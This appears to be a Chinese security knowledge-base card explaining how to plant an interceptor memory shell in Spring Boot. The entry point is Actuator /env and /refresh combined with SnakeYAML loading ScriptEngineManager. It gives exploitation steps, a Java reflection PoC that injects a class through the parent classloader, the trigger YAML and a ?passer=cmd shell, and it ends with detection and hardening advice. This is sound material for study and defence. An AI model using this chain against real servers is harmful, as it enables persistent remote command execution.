---
id: web-java-framework-spring-snakeyaml-memshell-thread-context-classloader-bridge
title: Spring Boot SnakeYAML 注入拦截器内存马：非 web 线程经 TomcatEmbeddedWebappClassLoader 取 Spring 上下文，parent 加载器 defineClass 跨隔离
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-snakeyaml-memshell-thread-context-classloader-bridge
aliases:
- SnakeYAML 内存马
- ScriptEngineManager 注入拦截器
- TomcatEmbeddedWebappClassLoader 取上下文
- 非 web 线程 RequestContextHolder 失败
- parent ClassLoader defineClass
- Spring Boot 内存马注入
tags:
- java
- spring
- spring-boot
- snakeyaml
- memshell
- interceptor
- classloader
- adapted-interceptors
- actuator
- bootstrap-location
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V828
  verified_at: '2026-11-15T19:21:36+08:00'
  notes: 已对照原文全文与35张图逐张核对：上传 jar 静态目录+127.0.0.1(图01)、/refresh 报 ScriptEngineManager 转换异常(图02)、回显写文件读 win-ke15...\administrator(图03)、NoClassDefFoundError WebApplicationContext(图05/07)、No thread-bound request found 与 RequestContextHolder ThreadLocal 源码/两个 NamedThreadLocal 哈希(图08-14)、LiveBeansView mbeanDomain null 与 NoSuchElementException(图15-17)、java-object-searcher 链 TCCL→StandardRoot→TomcatEmbeddedContext→ApplicationContext→ROOT(图18-24)、ClassCastException TomcatEmbeddedWebappClassLoader/URLClassLoader@7226(图27/28)、getBeanDefinitionNames 与 requestMappingHandlerMapping(图24/29/30)、TCCL.getParent()=URLClassLoader@4862(图32/33)、/tomcat 与 /yaml ?passer=whoami 回显(图25/26/34/35)均一致。修正两处：①原文线程截图实为名为 http-nio-...-exec-4 的 TaskThread，原稿『非 http-nio 请求线程』表述不准确，改为如实描述并保留原文对线程身份的未确认；②最终 jar 内嵌的是 Base64 Evil、Evil 再内嵌 Madao，已修正。staging 与 knowledge 同步。入口链与已有 actuator-bootstrap-location 卡、常规 interceptor memshell 卡相邻但阶段不同，append_scenario 成立；wiki 关联卡均存在；无受影响版本。未执行 jar/YAML/PoC。
---

# 一句话结论

通过 Actuator `/env` + `/refresh` 修改 `spring.cloud.bootstrap.location` 触发 SnakeYAML 后，`ScriptEngineManager` 会在非 web 请求线程中实例化 `ScriptEngineFactory`：此时 `RequestContextHolder` 取不到请求属性、`LiveBeansView.applicationContexts` 为空，但当前线程 TCCL 是 `TomcatEmbeddedWebappClassLoader`，可沿 `getResources().getContext()` → `TomcatEmbeddedContext` → 私有 `context`（Tomcat ApplicationContext）→ `getAttribute(WebApplicationContext.ROOT)` 拿到 Spring 上下文，反射 `getBean("requestMappingHandlerMapping")` 取 `adaptedInterceptors`；由于恶意 jar 的类由 YAML 创建的 URLClassLoader 加载，直接 add 会 `ClassCastException`，需用内嵌 Tomcat context 的 `getParentClassLoader()` 拿到主 WebApp 加载器，反射 `ClassLoader#defineClass` 把拦截器类字节定义进去再实例化，完成跨类加载器注入。

# 原理

- **入口链**：Spring Boot Actuator `/env` 未授权时可 POST `spring.cloud.bootstrap.location=<yaml-url>`，再 POST `/refresh` 触发 Spring Cloud 重新加载外部配置；远程 YAML 中的 `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["<jar-url>"]]]]` 让 SnakeYAML 实例化 `ScriptEngineManager`，后者经 URLClassLoader 加载攻击者 jar 中的 `ScriptEngineFactory`（ServiceLoader SPI）并执行其构造函数。
- **内网/不出网变体**：目标不能出网时，先把 jar 通过任意文件上传传到应用静态目录，再把 jar URL 写成 `http://127.0.0.1:<应用端口>/server/static/....jar`，让应用从自己拉取。
- **为什么 RequestContextHolder 取不到上下文**：`RequestContextHolder.getRequestAttributes()` 读的是线程绑定的 `NamedThreadLocal`（`requestAttributesHolder` / `inheritableRequestAttributesHolder`）；原文调试中 ScriptEngineFactory 构造时两个 ThreadLocal 均为空（截图的 `Thread.currentThread()` 是 Tomcat `TaskThread`，名字仍为 `http-nio-...-exec-4`；原文推测进入 ScriptEngineManager 后新创建了线程，但也承认对线程身份未完全搞懂），调用 `currentRequestAttributes()` 抛 `IllegalStateException: No thread-bound request found`。
- **为什么 LiveBeansView 也失败**：`LiveBeansView.registerApplicationContext()` 只在 `spring.liveBeansView.mbeanDomain` 属性非 null 时才把上下文加入 `applicationContexts`；Spring Boot 默认未设置该属性（调试中 `mbeanDomain: null`），集合为空，`iterator().next()` 抛 `NoSuchElementException`。
- **从 TCCL 桥接 Tomcat/Spring**：YAML 反序列化线程的 TCCL 是 `TomcatEmbeddedWebappClassLoader`；反射调用其父类链上的 `getResources()` 得 `StandardRoot`，再 `getContext()` 得 `TomcatEmbeddedContext`；私有字段 `context` 声明在父类 `StandardContext`，反射取出后是 Tomcat 的 `ApplicationContext`，其 attributes 中含 `org.springframework.web.context.WebApplicationContext.ROOT`（Spring `AnnotationConfigEmbeddedWebApplicationContext`）；再反射 `getBean("requestMappingHandlerMapping")` 取到 `AbstractHandlerMapping`，反射其父类链上的 `adaptedInterceptors` 得到拦截器 ArrayList。
- **类加载器隔离为什么导致失败**：JVM 判定两个类相同的依据是「全限定名 + 定义类加载器」。恶意 jar 中的类由 YAML 创建的 URLClassLoader（parent 为 `Launcher$AppClassLoader`）加载，而 `org.springframework.web.servlet.HandlerInterceptor` 由 WebApp 加载器加载，两者不是同一个类，`adaptedInterceptors.add(madao)` 或后续强转会抛 `ClassCastException: artsploit.Madao cannot be cast to ...HandlerInterceptor`；jar 内若依赖 Spring 类还会先报 `NoClassDefFoundError: org/springframework/web/context/WebApplicationContext`（把依赖打进 jar 只会让包变大，仍解决不了类身份问题）。
- **正确落点**：`TomcatEmbeddedContext.getParentClassLoader()`（或调试中 `TCCL.getParent()`）就是主 WebApp 加载器（`URLClassLoader`，加载了 Spring 类）；用反射调用 `ClassLoader#defineClass(byte[], int, int)` 把拦截器类字节定义到这个加载器上，再 `newInstance()` 加入 `adaptedInterceptors`，类的定义加载器与 Spring 一致，强转与调用都正常。最终 jar 只需一个极小的 `ScriptEngineFactory`（内含 Base64 的 Evil 字节与 defineClass 逻辑，Evil 再内嵌 Base64 的 Madao 字节），无需打包 Spring 依赖。

# 触发条件

- Spring Boot + Spring Cloud（可触发 bootstrap context refresh），且 Actuator `/env`、`/refresh` 暴露（或存在其他可触发 SnakeYAML 的入口与远程配置加载点）。
- SnakeYAML 版本/配置允许 `!!` 标签实例化 `ScriptEngineManager`；目标能拉取 jar（外网，或上传到自身静态目录后用 127.0.0.1 访问）。
- 应用为内嵌 Tomcat + Spring MVC（存在 `TomcatEmbeddedWebappClassLoader` 与 `requestMappingHandlerMapping`）。
- 攻击者能在非 web 线程中执行代码（本链由 YAML 反序列化提供）；WAF 未拦截 env/refresh 与 YAML 内容。

# 利用步骤

1. 判断 Actuator 是否暴露（`/env`、`/refresh`），并确认目标为内嵌 Tomcat + Spring MVC。
2. 准备 jar：仅含实现 `ScriptEngineFactory` 的类，构造函数中执行 TCCL 桥接与内存马注入；拦截器类字节以 Base64 内嵌，用反射 `defineClass` 定义到父加载器。
3. 上传 jar 到可访问静态目录（记录 URL），或托管在攻击者服务器；内网目标把 URL 改为 `http://127.0.0.1:<应用端口>/...jar`。
4. 写 YAML 并使其可访问，内容为 `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["<jar-url>"]]]]`。
5. POST `/env` 设置 `spring.cloud.bootstrap.location=<yaml-url>`，再 POST `/refresh`；异常栈中出现 `ScriptEngineManager` 相关转换错误说明已实例化。
6. 在构造函数中：TCCL → `getResources().getContext()` → TomcatEmbeddedContext → `context` → `WebApplicationContext.ROOT` → `getBean("requestMappingHandlerMapping")` → `adaptedInterceptors`；取 `getParentClassLoader()`，`defineClass(Madao字节)` 后实例化并 add。
7. 访问任意业务路径携带 `?passer=cmd` 验证命令执行；重启应用后内存马消失。

# PoC

```java
// ScriptEngineFactory 构造函数中的上下文与注入链（反射版，节选）
ClassLoader tcl = Thread.currentThread().getContextClassLoader();
java.lang.reflect.Method getResources = tcl.getClass().getSuperclass().getSuperclass().getMethod("getResources");
Object resources = getResources.invoke(tcl);
Object tomcatCtx = resources.getClass().getMethod("getContext").invoke(resources);

java.lang.reflect.Field contextField = tomcatCtx.getClass().getSuperclass().getDeclaredField("context");
contextField.setAccessible(true);
Object tomcatAppCtx = contextField.get(tomcatCtx);

Object root = tomcatAppCtx.getClass().getMethod("getAttribute", String.class)
        .invoke(tomcatAppCtx, "org.springframework.web.context.WebApplicationContext.ROOT");

Class<?> appCtxClass = root.getClass().getSuperclass().getSuperclass().getSuperclass().getSuperclass();
Object mapping = appCtxClass.getMethod("getBean", String.class).invoke(root, "requestMappingHandlerMapping");

java.lang.reflect.Field interceptorsField = mapping.getClass().getSuperclass().getSuperclass().getSuperclass()
        .getDeclaredField("adaptedInterceptors");
interceptorsField.setAccessible(true);
java.util.ArrayList<Object> list = (java.util.ArrayList<Object>) interceptorsField.get(mapping);

// 关键：用主 WebApp 加载器定义拦截器类，避免 ClassCastException
ClassLoader parent = (ClassLoader) tomcatCtx.getClass().getMethod("getParentClassLoader").invoke(tomcatCtx);
java.lang.reflect.Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass",
        new Class[]{byte[].class, int.class, int.class});
defineClass.setAccessible(true);
byte[] madaoBytes = java.util.Base64.getDecoder().decode(MADAO_BASE64);
Class<?> madao = (Class<?>) defineClass.invoke(parent, madaoBytes, 0, madaoBytes.length);
list.add(madao.newInstance());
```

```text
# 触发用 YAML
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://127.0.0.1:9090/server/static/img/xxxx.jar"]
  ]]
]
```

未在本机复现；原文章节包含 env/refresh 触发、异常栈与最终 `?passer=whoami` 回显截图。

# 变体与关联

- 入口与前置：[[web-java-framework-spring-actuator-bootstrap-location-yaml-rce]]（Actuator bootstrap.location + SnakeYAML ScriptEngineManager RCE）；本卡解决其后「注入内存马」阶段。
- 请求线程内的常规注入：[[web-java-framework-spring-mvc-interceptor-memshell]]（`RequestContextHolder` + `adaptedInterceptors`）；本卡是其非 web 线程 + 跨类加载器变体。
- 类加载器落点原理：[[web-java-classloader-memshell-webapp-loader-selection]]（defineClass 必须落在 WebApp 加载器，非请求线程/反序列化场景易 ClassNotFoundException/ClassCastException）。
- 容器/上下文桥接：[[web-java-classloader-cross-context-tomcat-container-tree-springboot-isolation]]（TomcatEmbeddedContext 需 getSuperclass 取 StandardContext 私有字段、ROOT context 取法）。
- 不出网 jar：[[web-java-deser-snakeyaml-loadas-object-field-no-egress-jar]]（原生流写 jar + file:// URLClassLoader）；本卡用上传静态目录 + 127.0.0.1 http URL。
- 非 web 线程上下文：[[web-java-rce-rasp-http-thread-context-new-thread-bypass]]。
- 变体：注入 Controller 路由而非拦截器；若 `spring.liveBeansView.mbeanDomain` 有值，LiveBeansView 路线可用；TCCL 不一定是 TomcatEmbeddedWebappClassLoader 时可按 ServletContext/StandardContext 反查；defineClass 也可落在 `ServletContext.getClassLoader()`。

# 检测与防御

- **入口**：移除/鉴权 Actuator（至少禁止 `/env`、`/refresh` 未授权访问），禁止修改 `spring.cloud.bootstrap.location`；升级 Spring Cloud/SnakeYAML，禁用不必要的 `!!` 标签与远程配置加载。
- **运行期**：RASP/Agent hook `ClassLoader#defineClass` 反射调用、`adaptedInterceptors.add`、`ScriptEngineManager`/`ScriptEngineFactory` 实例化、对 Tomcat `getResources()/getContext()` 与 `WebApplicationContext.ROOT` 的异常访问。
- **检测**：异常栈中的 `No thread-bound request found` 与 SnakeYAML/ScriptEngineManager 组合、同一 JVM 内出现由非 WebApp 加载器加载后又被 defineClass 的陌生类、`adaptedInterceptors` 出现非业务拦截器；重启应用可清除内存马，处置时优先重启并审计 Actuator 访问日志。
- **加固**：Actuator 仅内网/管理端口、强认证；WAF 拦截含 `!!javax.script.ScriptEngineManager`、`URLClassLoader` 的 YAML；上传目录禁止 jar 被解析/访问或独立域名；基线比对拦截器列表。
